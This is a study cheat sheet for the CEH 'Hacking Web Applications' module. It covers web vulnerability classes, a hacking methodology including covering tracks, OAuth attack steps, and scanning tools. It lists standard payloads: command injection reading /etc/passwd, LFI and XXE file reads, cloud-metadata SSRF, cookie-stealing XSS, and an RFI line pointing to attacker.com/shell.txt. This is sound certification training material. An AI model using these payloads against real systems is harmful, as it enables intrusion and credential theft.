# CEH Module 14 — Hacking Web Applications: Detailed Methodology Cheat Sheet

Source: Module 14_ Hacking Web Applications.pdf
Module: Hacking Web Applications (Module 14 of CEH v12/AI-enhanced edition)

---

## 1. WEB APPLICATION CONCEPTS AND ARCHITECTURE

### 1.1 Web Application Architecture
A web application is a client-server program that uses a web browser as the client. The web application consists of:

- **Client Tier**: Web browser that sends requests to the server and displays responses
- **Presentation Tier (Web Server)**: Handles HTTP requests/responses; serves static/dynamic content; examples: Apache, IIS, Nginx
- **Application Tier (Application Server)**: Executes business logic; processes data; generates dynamic content; examples: Tomcat, JBoss, WebLogic
- **Data Tier (Database Server)**: Stores and manages data; examples: MySQL, PostgreSQL, Oracle, SQL Server

### 1.2 Web Application Threats
Common threats targeting web applications:
- SQL injection
- Cross-site scripting (XSS)
- Cross-site request forgery (CSRF)
- Broken authentication and session management
- Insecure direct object references (IDOR)
- Security misconfiguration
- Sensitive data exposure
- XML External Entity (XXE) injection
- Insecure deserialization
- Server-Side Request Forgery (SSRF)
- Directory traversal
- Clickjacking
- JavaScript hijacking
- Username enumeration

---

## 2. WEB APPLICATION VULNERABILITIES AND ATTACK TECHNIQUES

### 2.1 Injection Attacks

#### SQL Injection (SQLi)
Occurs when user-supplied data is included in SQL queries without proper sanitization, allowing attackers to manipulate database queries.

**Injection Points:**
- Login forms
- Search fields
- URL parameters
- HTTP headers
- Cookies

**SQLi Techniques:**
- **In-band (Classic) SQLi**: Error-based, Union-based
- **Inferential (Blind) SQLi**: Boolean-based, Time-based
- **Out-of-band SQLi**: DNS/HTTP data exfiltration

#### Command Injection
Occurs when an application passes unsafe user-supplied data to a system shell.

**Injection Points:**
- Form fields
- URL parameters
- File upload parameters
- API endpoints

**Command Injection Vectors:**
- `;`, `&`, `&&`, `|`, `||`, newline characters
- Backtick (\`) command substitution
- `$(command)` substitution

#### LDAP Injection
Occurs when user-supplied data is included in LDAP queries without sanitization.

**Injection Points:**
- Authentication forms
- Search fields
- Directory lookup parameters

**LDAP Injection Characters:**
- `*` (wildcard), `(`, `)`, `\\`, `&`, `|`

#### File Injection (Remote/Local File Inclusion)
Occurs when an application includes files based on user-supplied input without validation.

**Injection Points:**
- File upload fields
- Page include parameters
- Template parameters

#### Server-Side JavaScript Injection
Occurs when user input is passed to JavaScript evaluation functions on the server.

**Dangerous Functions:**
- `eval()`
- `setTimeout()`
- `setInterval()`
- `Function()`
- Code serialization/deserialization

#### Server-Side Include (SSI) Injection
Occurs when SSI directives are injected into web pages that are parsed by the server.

**SSI Directive Characters:**
- `<!--#` directive marker
- `exec`, `include`, `echo`, `config`, `flastmod`, `fsize`

#### Server-Side Template Injection (SSTI)
Occurs when user input is embedded into server-side templates.

**Template Engines:**
- Jinja2 (Python)
- Handlebars (JavaScript)
- Thymeleaf (Java)
- Freemarker, Velocity (Java)
- Twig, Smarty (PHP)

#### Log Injection
Occurs when unsanitized user input is written to log files.

**Injection Vectors:**
- Script tags in log parameters
- SQL code in log entries
- Control characters in log files

#### HTML Injection
Occurs when unsanitized HTML is rendered in the browser.

**Injection Vectors:**
- `<script>`, `<iframe>`, `<img>`, `<body>` tags
- Event handlers (`onload`, `onerror`, `onclick`)

#### CRLF Injection
Occurs when CR (`\r`, `%0d`) and LF (`\n`, `%0a`) characters are injected into HTTP headers.

**Injection Vectors:**
- URL parameters reflected in headers
- User input in `Location` or `Set-Cookie` headers

### 2.2 Broken Authentication and Session Management

**Vulnerabilities:**
- Weak session IDs (predictable, sequential)
- Session IDs in URLs (URL rewriting)
- Session fixation
- Session timeout not enforced
- Passwords stored in plaintext or weak hashing
- No account lockout after failed attempts

**Session Attack Vectors:**
- Session hijacking (steal session cookie/token)
- Session fixation (force user to use known session ID)
- Session replay (replay captured session)

### 2.3 Sensitive Data Exposure / Cryptographic Failures

**Exposure Vectors:**
- Credit card numbers, SSNs, authentication credentials
- Data transmitted without TLS
- Data stored without encryption
- Weak cryptographic algorithms (MD5, SHA-1)
- Passwords hashed with weak algorithms

### 2.4 XML External Entity (XXE) Injection

**XXE Attack Vectors:**
- External DTD references in XML documents
- `<!ENTITY>` declarations with SYSTEM/PUBLIC identifiers
- XML file upload functions without XSD validation

### 2.5 Broken Access Control

**Access Control Vulnerabilities:**
- IDOR (Insecure Direct Object Reference)
- Vertical privilege escalation
- Horizontal privilege escalation
- Missing function-level access control
- Insecure ID generation (sequential, guessable)

**IDOR Technique via Parameter Pollution:**
1. Identify a parameter referencing an internal object (e.g., `user_id=321`)
2. Send two parameters: `user_id=654&user_id=321`
3. Application verifies the first parameter as the attacker's own ID
4. Application processes the request as authorized, bypassing IDOR check

### 2.6 Security Misconfiguration

**Misconfiguration Vectors:**
- Default accounts and passwords
- Unnecessary services enabled
- Verbose error messages
- Directory listings enabled
- Missing security headers
- Default sample files and frameworks
- Management interfaces exposed to public Internet

### 2.7 Cross-Site Scripting (XSS)

**XSS Types:**
- **Reflected XSS**: Malicious script reflected off the web server (search results, error messages)
- **Stored XSS**: Malicious script permanently stored on the server (database, comment fields)
- **DOM-based XSS**: Vulnerability in client-side code, not server-side

**XSS Injection Points:**
- Form fields
- URL parameters
- HTTP headers (User-Agent, Referer)
- Cookies
- Hidden fields

**XSS Payload Vectors:**
- `<script>alert(1)</script>`
- `<img src=x onerror=alert(1)>`
- `<svg onload=alert(1)>`
- `javascript:alert(1)` in href attributes
- Event handler attributes

### 2.8 Insecure Deserialization

**Deserialization Attack Vectors:**
- Untrusted data deserialized without integrity checks
- Dangerous methods: `__wakeup`, `__destruct`, `__invoke` (PHP)
- Serialized objects with malicious code
- Type confusion during deserialization

### 2.9 Using Components with Known Vulnerabilities

**Component Vectors:**
- Outdated libraries and frameworks
- Unpatched dependencies
- Transitive dependencies with known CVEs
- Components from untrusted sources

### 2.10 Insufficient Logging and Monitoring

**Logging Weaknesses:**
- No logging of security events
- Logs not monitored in real-time
- Log injection via unsanitized input
- Logs stored in insecure locations

### 2.11 Server-Side Request Forgery (SSRF)

**SSRF Attack Vectors:**
- User-supplied URLs fetched by the server
- Image upload/preview features
- Webhook URLs
- XML processors resolving external entities
- Import/export functionality

**SSRF Targets:**
- Internal services (127.0.0.1, localhost)
- Cloud metadata endpoints (169.254.169.254)
- Internal network scanning
- File:// protocol access

### 2.12 Directory Traversal

**Directory Traversal Vectors:**
- `../` sequences in file paths
- `..\\` sequences (Windows)
- URL-encoded traversal (%2e%2e%2f)
- Unicode traversal (%u002e%u002e%u002f)

### 2.13 Unvalidated Redirects and Forwards

**Redirect Vectors:**
- User-supplied `url` or `redirect` parameters
- Open redirect endpoints
- Forward parameters without whitelist validation

### 2.14 Clickjacking

**Clickjacking Vectors:**
- Transparent iframe overlays
- UI redress attacks
- Mouse movement tracking to trick clicks

### 2.15 JavaScript Hijacking

**JavaScript Hijacking Vectors:**
- JSONP endpoints returning sensitive data
- Cross-domain script inclusion
- JavaScript arrays/objects exposed via GET endpoints

### 2.16 Username Enumeration

**Enumeration Vectors:**
- Login forms with different responses for valid/invalid usernames
- "Forgot Password" pages revealing username existence
- Registration pages indicating username taken
- Timing differences in responses
- Error message specificity

### 2.17 Attack on Password Reset Mechanism

**Password Reset Vectors:**
- Predictable reset tokens
- Reset links without expiration
- Token reuse
- No rate limiting on reset requests
- Password reset via email without additional verification

### 2.18 Same-Site Attacks

**Same-Site Attack Vectors:**
- CSRF via cross-site form submission
- Missing CSRF tokens
- Predictable CSRF tokens
- SameSite cookie attribute not set

---

## 3. WEB APPLICATION HACKING METHODOLOGY

### 3.1 Methodology Steps

| Step | Description |
|------|-------------|
| **1. Reconnaissance** | Gather information about the target web application (technologies, endpoints, parameters, directory structure) |
| **2. Scanning** | Identify open ports, services, and potential entry points on the web server |
| **3. Enumeration** | Discover hidden files, directories, parameters, and functionality |
| **4. Vulnerability Analysis** | Identify security flaws using manual testing and automated scanners |
| **5. Exploitation** | Exploit identified vulnerabilities to gain unauthorized access |
| **6. Maintaining Access** | Establish persistent access to the compromised application |
| **7. Covering Tracks** | Remove evidence of the attack |

---

## 4. RECONNAISSANCE TECHNIQUES

### 4.1 Information Gathering
- Identify web technologies used (web server, CMS, frameworks, programming languages)
- Enumerate subdomains and virtual hosts
- Discover directory structure and file paths
- Identify input fields and parameters
- Analyze client-side code (JavaScript, HTML source)

### 4.2 Web Application Fingerprinting
- HTTP headers analysis (Server, X-Powered-By, X-AspNet-Version)
- Error message analysis
- Default page identification
- Technology-specific fingerprints

### 4.3 Source Code Review
Review source code to identify:
- Authentication mechanisms
- Session management logic
- Data validation functions
- Database queries
- File inclusion patterns
- Hardcoded credentials
- Logic flaws

---

## 5. SCANNING AND ENUMERATION TECHNIQUES

### 5.1 Directory and File Brute Forcing
Discover hidden files and directories on the web server.

**Tools:** Dirbuster, gobuster, ffuf, Wfuzz, Dirhunt

**gobuster command:**
```
gobuster dir -u [target_URL] -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

**Wfuzz command:**
```
wfuzz -c -z file,/usr/share/wordlists/dirb/common.txt --hc 404 http://[target]/FUZZ
```

**ffuf command:**
```
ffuf -u http://[target]/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

### 5.2 Parameter Enumeration
Discover input parameters on web forms and URLs.

**Techniques:**
- Analyze HTML source for form fields and hidden inputs
- Review JavaScript files for API endpoints and parameters
- Use Burp Suite to intercept and analyze requests
- Use parameter discovery tools

---

## 6. VULNERABILITY ANALYSIS TECHNIQUES

### 6.1 Manual Testing Techniques
- Input validation testing (special characters, long strings, SQL metacharacters)
- Authentication bypass testing
- Session management testing
- Access control testing (horizontal/vertical privilege escalation)
- File upload testing
- Business logic testing

### 6.2 Automated Scanning Tools

| Tool | Source | Description |
|------|--------|-------------|
| **Burp Suite** | https://portswigger.net | Web application security testing; intercepting proxy, scanner, repeater, intruder, sequencer |
| **OWASP ZAP** | https://www.zaproxy.org | Free web app security scanner; automated and manual testing |
| **Acunetix WVS** | https://www.acunetix.com | Web vulnerability scanner; SQL injection, XSS detection |
| **N-Stalker Web App Security Scanner** | https://www.nstalker.com | 39,000 web attack signatures; SQLi, XSS detection |
| **Veracode** | https://www.veracode.com | SAST, DAST, and SCA scanning |
| **Invicti** | https://www.invicti.com | DAST + IAST scanning for web applications |
| **Nessus** | https://www.tenable.com | Vulnerability scanning |
| **Nikto** | https://cirt.net | Web server scanner for dangerous files/CGIs |
| **AppScan Standard** | https://www.hcl-software.com | Web application security scanning |
| **WebScarab** | https://owasp.org | Web application fuzz testing |
| **Defensics** | https://www.synopsys.com | Fuzz testing tool |
| **ffuf** | https://github.com | Web fuzzer for directory/parameter brute forcing |
| **Astra** | https://github.com | REST API vulnerability scanning |
| **Fuzzapi** | https://github.com | REST API vulnerability scanning |
| **AppSpider** | https://www.rapid7.com | REST API vulnerability scanning |
| **Vooki** | https://www.vegabird.com | REST API vulnerability scanning |

---

## 7. EXPLOITATION TECHNIQUES

### 7.1 SQL Injection Exploitation

**Error-Based SQLi:**
- Inject single quote (`'`) to generate database errors
- Use `UNION SELECT` to extract data
- Use `ORDER BY` to determine column count

**Blind SQLi:**
- Boolean-based: `AND 1=1` vs `AND 1=2` to observe response differences
- Time-based: `SLEEP(5)` or `WAITFOR DELAY '0:0:5'` to observe delays

**Out-of-Band SQLi:**
- DNS exfiltration via `LOAD_FILE()` or `SELECT ... INTO OUTFILE`
- HTTP exfiltration via URL-based functions

### 7.2 Command Injection Exploitation

**Command Separators:**
- Linux: `;`, `&`, `&&`, `|`, `||`, newline
- Windows: `&`, `&&`, `|`, `||`

**Command Substitution:**
- Backtick: `` `command` ``
- Dollar: `$(command)`

### 7.3 LDAP Injection Exploitation

**LDAP Filter Manipulation:**
- Inject `*` to match all entries
- Inject `)(|(objectClass=*` to bypass authentication
- Inject `))%00` to null-terminate filters

### 7.4 File Inclusion Exploitation

**Local File Inclusion (LFI):**
- `../../../etc/passwd`
- `../../../var/log/apache2/access.log`
- `/proc/self/environ`

**Remote File Inclusion (RFI):**
- `http://attacker.com/shell.txt`
- `php://input`
- `data://text/plain,<?php ... ?>`

### 7.5 Server-Side Template Injection (SSTI) Exploitation

**Payload Examples:**
- Jinja2: `{{7*7}}`, `{{config}}`, `{{self.__init__.__globals__}}`
- Freemarker: `${7*7}`, `${"freemarker.template.utility.Execute"?new()("id")}`
- Twig: `{{7*7}}`, `{{_self.env.registerUndefinedFilterCallback("system")}}`

### 7.6 XXE Injection Exploitation

**XXE Payload:**
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

**Blind XXE:**
- Out-of-band data exfiltration via external DTD
- Error-based XXE with parameter entities

### 7.7 SSRF Exploitation

**SSRF Payloads:**
- `http://127.0.0.1:8080/admin`
- `http://169.254.169.254/latest/meta-data/` (AWS metadata)
- `file:///etc/passwd`
- `gopher://127.0.0.1:6379/`

### 7.8 Cross-Site Scripting (XSS) Exploitation

**Reflected XSS:**
- Inject `<script>alert(document.cookie)</script>` into URL parameters
- Craft malicious link and send to victim

**Stored XSS:**
- Inject malicious script into comment fields, user profiles, database
- Script executes when other users view the page

**DOM-based XSS:**
- Exploit client-side JavaScript that processes URL fragments (`#`)
- Manipulate `document.location`, `document.URL`, `document.documentURI`

### 7.9 Insecure Deserialization Exploitation

**Deserialization Payloads:**
- Java: ysoserial gadgets (CommonsCollections, JRE8u20)
- PHP: PHPGGC gadgets, `__wakeup` magic method
- Python: pickle deserialization with `__reduce__`
- .NET: LosFormatter, ObjectStateFormatter gadgets

### 7.10 Cross-Site Request Forgery (CSRF) Exploitation

**CSRF Attack:**
1. Identify state-changing endpoint without CSRF token
2. Craft HTML form or `` tag pointing to endpoint
3. Lure victim to page containing the exploit
4. Victim's browser sends request with their session cookie

### 7.11 Clickjacking Exploitation

**Clickjacking Attack:**
1. Embed target page in transparent iframe
2. Overlay malicious buttons on top of iframe
3. Trick user into clicking buttons that interact with target page

### 7.12 JavaScript Hijacking Exploitation

**JavaScript Hijacking:**
1. Identify JSONP endpoint returning sensitive data via `<script>` tag
2. Include endpoint in malicious page with `<script src="...">`
3. Override JavaScript array/object constructors to capture data

### 7.13 Username Enumeration Exploitation

**Enumeration Techniques:**
- Login form: Different error messages for valid vs invalid usernames
- Forgot password: Different responses for existing vs non-existing usernames
- Registration: Different responses for taken vs available usernames
- Timing attacks: Different response times for valid vs invalid usernames

### 7.14 Password Reset Mechanism Attack

**Attack Vectors:**
- Predictable reset tokens
- Token reuse across multiple requests
- No expiration on reset links
- Email interception or manipulation

### 7.15 IDOR via Parameter Pollution

**Attack Steps:**
1. Identify parameter referencing internal object (e.g., `user_id=321`)
2. Send `user_id=654&user_id=321`
3. Application processes as authorized, bypassing access control

---

## 8. API HACKING METHODOLOGY

### 8.1 OAuth Attacks

#### Attack on 'Connect' Request
**Steps:**
1. Attacker opens a fake account on the provider's website
2. Attacker initiates "Connect" operation with client through fake account, halting authorization server redirects
3. Attacker creates malicious page using CSRF to:
   - Log user out on provider
   - Log user in on provider using fake account credentials
   - Spoof first request to connect provider account with client (GET request inside `` tag)
4. Victim opens malicious page; account logged out and connected as fake account
5. Attacker's fake account connected with victim's account on client side
6. Attacker logs into victim's account using fake account

#### Attack on 'redirect_uri'
**Steps:**
1. Attacker leaks data through vulnerable page on client domain (e.g., `https://xyz.com/vuln`)
2. Attacker installs malicious JavaScript on page; page sends URL (with parameters/fragments) to attacker
3. Attacker creates page prompting user to open malicious link:
   `https://provider.com/oauth/authorize?client_id=CLIENTID&response_type=auth_code&redirect_uri=https%3A%2F%2Fxyz.com%2Fvuln`
4. Victim opens link; user agent redirected to `https://xyz.com/vuln?code=CODE`; CODE exfiltrated
5. Attacker uses retrieved code to get access token via authentic `redirect_uri`

#### CSRF on Authorization Response
**Steps:**
1. Attacker opens fake account on provider
2. Attacker starts "Connect" operation, halts authorization server redirects, stores authorization_code
3. Attacker persuades user to send request to `https://xyz.com/[provider]/login?code=Auth_Code`
4. When victim logs in, attacker's fake account connected to victim's account
5. Attacker signs in as victim using fake account on provider

#### Access Token Reusage
**Steps:**
1. Attacker develops legitimate client application "clientA" and enrolls with provider
2. Attacker lures victim into accessing "clientA" and gains victim's access token
3. Victim accesses "clientB" using implicit grant; authorization server redirects to `https://clientB.com/callback#access_token=ACCESSTOKEN`
4. Attacker opens URL with client's access_token
5. Attacker verified as valid entity by "client"; one access token works on many clients

#### SSRF Using Dynamic Client Registration Endpoint
**Vulnerable POST request:**
```
POST /connect/register HTTP/1.1
Content-Type: application/json
Host: server.certifiedhacker.com
Authorization: Bearer eyJhbG....eyJ ...

{
    "application_type": "web app",
    "redirect_uris": ["https://client.certifiedhacker.com/callback"],
    "client_name": "Sample Test",
    "logo_uri": "https://client.certifiedhacker.com/logo.png",
    "subject_type": "pairwise",
    "sector_identifier_uri": "https://certifiedhacker.com/rdrct_uris.json",
    "token_endpoint_auth_method": "client_secret_basic",
    "jwks_uri": "https://client.certifiedhacker.com/public_keys.jwks",
    "contacts": ["hacker@certifiedhacker.com"],
    "request_uris": ["https://client.certifiedhacker.com/rf.txt"]
}
```

**Vulnerable parameters:** `logo_uri`, `jwks_uri`, `request_uris`

#### WebFinger User Enumeration
**Technique:** Use `/.well-known/webfinger` with username "anonymous" to validate genuine user account on server; response contains valid URL in form `http://host/user` in rel parameter value

#### Exploiting Flawed Scope Validation

**Authorization Code Grant Type:**
1. Attacker registers for OAuth service used by target resource owner for malicious client `https://xyz.com`
2. Victim opens attacker's malicious client application
3. Attacker initiates request to OAuth provider for access using OpenID email scope
4. User authorizes; attacker attains authorization code
5. Attacker initiates scope escalation adding additional scope:
   ```
   client_id=12345&client_secret=SECRET&redirect_uri=https://xyz.com/callback&grant_type=authorization_code&code=a1b2c3d4e5f6g7h8&scope=openid%20email%20profile
   ```
6. Attacker attains new access token with escalated scope
7. Attacker accesses additional data via API calls

**Implicit Grant Type:**
1. Attacker targets vulnerable client using implicit grant-type process (`https://xyz.com/vuln`)
2. Client obtains approval; access token generated; attacker pockets it
3. Attacker initiates new request to OAuth provider with altered scope `/userinfo`
4. Attacker accesses additional user information until OAuth server validates scope

### 8.2 Other API Hacking Techniques

#### Reverse Engineering
Invoke APIs in reverse order to identify flaws obfuscated in real-time usage. Example: reverse order flow (order accepted → order linked → order made) to crash internal API connecting orders to accounts.

#### User Spoofing
Conceal original identity and masquerade as legitimate privileged user using credentials obtained from phishing or information leakage. Perform privilege escalation by redirecting URI functions, injecting code, or bombarding API with excessive data.

#### Man-in-the-Middle Attacks
Intercept API communications; provide fake links appearing legitimate. Domain squatting and copying API resource location (e.g., `API.io/media/function` vs `APO.io/media/function`).

#### Session Replay Attacks
Obtain session IDs and replay them to server; rewind session time to prompt server to disclose information as though similar request made again.

#### Social Engineering via API
Phishing and spear-phishing to trick users into divulging credentials; capture data and launch further attacks (modify account details, illegitimate transactions).

### 8.3 REST API Vulnerability Scanning

**Tools:** Astra, Fuzzapi, w3af, AppSpider, Vooki, OWASP ZAP

**Astra capabilities:** Detect and exploit REST API vulnerabilities (XSS, SQL injection, information leakage, CSRF, broken authentication, JWT attack, blind XXE, CRLF, CORS misconfiguration, rate limiting)

### 8.4 Bypassing IDOR via Parameter Pollution
Use Burp Suite to proxy traffic to REST API endpoints; send both attacker's `user_id` and victim's `user_id` in GET request to gain unauthorized access.

---

## 9. ENCODING SCHEMES

### 9.1 URL Encoding
Replaces unusual ASCII characters with `%` followed by two-digit hexadecimal ASCII code:
- `%3d` = `=`
- `%0a` = New line
- `%20` = Space

### 9.2 HTML Encoding
Replaces unusual characters with HTML entity strings recognizable in HTML documents.

### 9.3 Unicode Encoding
- **16-bit Unicode**: `%u` followed by Unicode codepoint in hex (e.g., `%u2215` = `/`)
- **UTF-8**: Each byte in hex format prefixed with `%` (e.g., `%c2%a9` = `©`)

### 9.4 Base64 Encoding
Represents binary data using printable ASCII characters; used for email attachments and encoding user credentials.

### 9.5 Hex Encoding
Uses hex value of every character to represent collection of characters for transmitting binary data:
- Hello: `48 65 6C 6C 6F`
- Jason: `4A 61 73 6F 6E`

---

## 10. WHITELISTING VS BLACKLISTING

### 10.1 Application Whitelisting
Specifies list of permitted applications/components (software libraries, plugins, extensions, configuration files). Prevents unauthorized execution and spreading of malicious programs.

### 10.2 Application Blacklisting
Specifies malicious applications not permitted to execute. Threat-centric; cannot detect modern threats; requires regular updates.

### 10.3 URL Whitelisting Methods
- Allow access to all URLs except blocked ones
- Block access to all URLs except permitted ones
- Define exceptions to restrictive blacklists
- Allow browser to open specific applications via external protocol handlers

### 10.4 URL Blacklisting Methods
- Allow access to all URLs except blocked ones
- Block access to all URLs except permitted ones
- Define exceptions to restrictive blacklists
- Allow browser to open specific apps

---

## 11. FUZZ TESTING METHODOLOGY

### 11.1 Steps of Fuzz Testing
1. Identify the target system
2. Identify inputs
3. Generate fuzzed data
4. Execute the test using fuzz data
5. Monitor system behavior
6. Log defects

### 11.2 Fuzz Testing Strategies

| Strategy | Description |
|----------|-------------|
| **Mutation-Based** | Current data samples create new test data; new data mutates to generate further random data. Starts with valid sample and keeps mutating. |
| **Generation-Based** | New data generated from scratch; amount predefined based on testing model. |
| **Protocol-Based** | Protocol fuzzer sends forged packets to target application. Requires detailed knowledge of protocol format. Write specifications into fuzzer tool; perform model-based test generation with irregularities in data contents, sequence. |

### 11.3 Fuzz Testing Tools

| Tool | Source | Description |
|------|--------|-------------|
| **WebScarab** | https://owasp.org | Web application fuzz testing |
| **Burp Suite** | https://portswigger.net | Web application fuzz testing |
| **AppScan Standard** | https://www.hcl-software.com | Web application fuzz testing |
| **Defensics** | https://www.synopsys.com | Fuzz testing tool |
| **ffuf** | https://github.com | Web fuzzer |
| **Wfuzz** | http://www.edge-security.com | Web application brute-forcer |

### 11.4 Wfuzz Directory Fuzzing Example
```
wfuzz -c -z file,/usr/share/wordlists/dirb/common.txt --hc 404 http://www.moviescope.com/FUZZ
```
- `-c`: Continue operation after empty response
- `-z file,/usr/share/wordlists/dirb/common.txt`: Fuzzing value from file
- `--hc 404`: Hide HTTP 404 responses
- `http://www.moviescope.com/FUZZ`: Target with FUZZ placeholder

### 11.5 AI-Powered Fuzz Testing
**Key features:**
- Automated crafting of complex inputs using ML algorithms
- Pattern recognition and effective input prediction
- Continuous learning and real-time feedback
- Enhanced testing efficiency and coverage

**Prompt Fuzzer** (https://github.com): AI-powered fuzz testing tool for GenAI applications; assesses system prompt security by simulating prompt injections; uses LLMs to analyze responses and assign security scores.

---

## 12. AI-POWERED APPLICATION SECURITY TESTING

### 12.1 AI-Powered SAST Tools

| Tool | Source | Key Features |
|------|--------|-------------|
| **Code Genie AI** | https://www.rohanhall.com | Automated vulnerability scanning, advanced pattern recognition, prioritized risk assessment, actionable recommendations |
| **Codiga** | https://www.codiga.io | Customizable static code analysis with AI, real-time feedback, automated vulnerability detection and fixes |
| **Corgea** | https://corgea.com | Automates generation of precise fixes, streamlines remediation |
| **Checkmarx SAST** | https://checkmarx.com | AI-powered vulnerability remediation automation |
| **Snyk Code** | https://snyk.io | DeepCode AI trained on security-specific data |
| **CodeThreat** | https://www.codethreat.com | AI-driven white-box fuzz testing for embedded software |
| **DryRun Security** | https://www.dryrun.security | Contextual security analysis and generative AI |
| **CodeIntelligence** | https://www.code-intelligence.com | AI and fuzz testing for embedded software systems |

### 12.2 AI-Powered DAST Tools

| Tool | Source | Key Features |
|------|--------|-------------|
| **ZeroThreat.ai** | https://zerothreat.ai | Intelligent crawling, threat intelligence integration, minimizing false positives, CI/CD integration, fast scanning |
| **VoltSec.io** | https://www.voltsec-io.com | AI-driven analysis with certified ethical hacker knowledge |
| **AppCheck** | https://appcheck-ng.com | Automated penetration testing at scale with AI algorithms |
| **Aptori** | https://aptori.dev | AI reconnaissance phase, identifies potential attack vectors |
| **Pentest Copilot** | https://copilot.bugbase.ai | Automated testing, real-time vulnerability detection, detailed reporting |
| **Hackules** | www.hackules.com | AI-enhanced vulnerability detection and prioritization |
| **Beagle Security** | www.beaglesecurity.com | Automated vulnerability assessment, CI/CD integration |
| **Veracode** | https://www.veracode.com | Static, dynamic, and software composition analysis |
| **Vigilocity** | https://www.vigilocity.com | Real-time security monitoring and incident response |
| **DevOps.Security** | https://www.devops.security | Automated vulnerability scanning, secret management, access control |

---

## 13. SOURCE CODE REVIEW

Source code reviews detect bugs and irregularities in web applications. Performed manually or using automated tools to identify:
- Authentication functions
- Session management logic
- Data validation functions
- Unvalidated data vulnerabilities
- Poor coding techniques

---

## 14. QUICK REFERENCE CHEAT SHEET — KEY COMMANDS

### Directory/File Brute Forcing
```
gobuster dir -u [target_URL] -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
wfuzz -c -z file,/usr/share/wordlists/dirb/common.txt --hc 404 http://[target]/FUZZ
ffuf -u http://[target]/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

### IDOR via Parameter Pollution
```
api.xyz.com/profile/user_id=654&user_id=321
```

### OAuth Malicious Redirect URI
```
https://provider.com/oauth/authorize?client_id=CLIENTID&response_type=auth_code&redirect_uri=https%3A%2F%2Fxyz.com%2Fvuln
```

### SSRF Payloads
```
http://127.0.0.1:8080/admin
http://169.254.169.254/latest/meta-data/
file:///etc/passwd
gopher://127.0.0.1:6379/
```

### XXE Payload
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

### SQL Injection Test Payloads
```
' OR 1=1 --
' UNION SELECT 1,2,3 --
'; WAITFOR DELAY '0:0:5' --
```

### Command Injection Payloads
```
; cat /etc/passwd
| whoami
&& dir
`id`
$(whoami)
```

### LFI Payloads
```
../../../etc/passwd
../../../var/log/apache2/access.log
/proc/self/environ
```

### SSTI Payloads
```
{{7*7}}                          # Jinja2/Twig
${7*7}                           # Freemarker
{{self.__init__.__globals__}}    # Jinja2 object access
```

### XSS Payloads
```
<script>alert(document.cookie)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
javascript:alert(1)
```

---

## 15. COMPLETE WEB APPLICATION HACKING METHODOLOGY SUMMARY

| Phase | Technique | Tools | Key Steps/Commands |
|-------|-----------|-------|-------------------|
| **Reconnaissance** | Technology fingerprinting, subdomain enumeration | Browser, Burp Suite, Nmap | Analyze HTTP headers, error messages, default pages |
| **Scanning** | Port/service discovery, open port identification | Nmap, Nessus | Identify web server ports (80, 443, 8080, 8443) |
| **Enumeration** | Directory/file brute forcing, parameter discovery | gobuster, Wfuzz, ffuf, Dirhunt | `gobuster dir -u [URL] -w [wordlist]` |
| **Vulnerability Analysis** | Manual testing, automated scanning | Burp Suite, OWASP ZAP, Acunetix, Nikto, N-Stalker | Intercept requests, test input fields, run automated scans |
| **SQL Injection** | Error-based, blind, out-of-band | Burp Suite, sqlmap | `'` test, `UNION SELECT`, `SLEEP(5)` |
| **Command Injection** | Command separators, substitution | Burp Suite | `;`, `&`, `\``, `$(command)` |
| **LDAP Injection** | Filter manipulation | Burp Suite | `*`, `)(|(objectClass=*` |
| **File Inclusion** | LFI, RFI | Browser, Burp Suite | `../../../etc/passwd`, `http://attacker.com/shell` |
| **SSTI** | Template injection | Burp Suite | `{{7*7}}`, `${7*7}` |
| **XXE** | External entity injection | Burp Suite | `<!ENTITY xxe SYSTEM "file:///etc/passwd">` |
| **SSRF** | Server-side request forgery | Burp Suite | `http://169.254.169.254/`, `file:///etc/passwd` |
| **XSS** | Reflected, stored, DOM-based | Burp Suite, XSSHunter | `<script>alert(1)</script>`, `onerror=alert(1)` |
| **Insecure Deserialization** | Object injection | ysoserial, PHPGGC | Gadget chains, `__wakeup`, `__reduce__` |
| **CSRF** | Cross-site request forgery | Burp Suite | Craft HTML form without CSRF token |
| **Clickjacking** | iframe overlay | Browser | Transparent iframe with overlay buttons |
| **JavaScript Hijacking** | JSONP hijacking | Browser | Override array constructors, `<script src>` |
| **Username Enumeration** | Response analysis | Burp Suite, Intruder | Compare responses for valid/invalid usernames |
| **Password Reset Attack** | Token manipulation | Burp Suite | Predictable tokens, no expiration, token reuse |
| **IDOR via Parameter Pollution** | Duplicate parameters | Burp Suite | `user_id=654&user_id=321` |
| **OAuth Attacks** | Connect request, redirect_uri, CSRF, token reusage | Burp Suite, browser | Fake account, CSRF, malicious redirect_uri |
| **REST API Scanning** | API vulnerability scanning | Astra, Fuzzapi, w3af, AppSpider, OWASP ZAP | Scan API endpoints for vulnerabilities |
| **Fuzz Testing** | Mutation, generation, protocol-based | WebScarab, Burp Suite, ffuf, Defensics | Generate fuzzed data, execute tests, monitor behavior |
| **AI-Powered Testing** | SAST, DAST, fuzz testing | ZeroThreat.ai, Code Genie AI, Codiga, Prompt Fuzzer | AI-driven vulnerability detection and analysis |
| **Source Code Review** | Manual and automated code review | Various SAST tools | Review authentication, session management, data validation |

---

*End of Cheat Sheet — CEH Module 14: Hacking Web Applications*
